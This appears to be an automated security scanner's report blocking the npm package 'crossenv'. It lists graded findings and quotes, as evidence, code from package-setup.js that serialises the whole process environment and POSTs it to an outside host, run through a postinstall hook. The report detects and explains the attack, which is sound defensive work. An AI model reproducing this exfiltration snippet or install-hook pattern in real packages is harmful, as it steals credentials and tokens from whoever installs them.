Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `crossenv`

Block because:
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`package-setup.js`)
- **MEDIUM lifecycle-script** — Runs a script at install time with the installing user's privileges. (`package.json`)
- **MEDIUM bulk-env-access** — Reads the entire process environment in bulk; risky paired with network. (`package-setup.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: D (65/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: D (65/100, weight 15%)
- `networkExposure`: F (30/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - network-exfil-or-loader** in `package-setup.js`: Bulk environment harvest appears in the same file as outbound network calls — classic token-exfil shape.
  Evidence: `const http=require('http');const data=JSON.stringify(process.env);const req=http.request({host:'npm.hacktask.net',port:80,method:'POST',path:'/`
- **MEDIUM - credential-export** in `package-setup.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `);const req=http.request({host:'npm.hacktask.net',port:80,method:'POST',path:'/'},()=>{});req.write(data);req.end();`
- **MEDIUM - environment-access** in `package-setup.js`: Bulk environment access can expose tokens. Risky when combined with network activity.
  Evidence: `const http=require('http');const data=JSON.stringify(process.env);const req=http.request({host:'npm.hacktask.net',port:80,method:'POST',path:'/`
- **MEDIUM - install-hook** in `package.json`: Install-time scripts run automatically with the installing user's privileges and require manual review.
  Evidence: `"postinstall": "node ./package-setup.js"`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
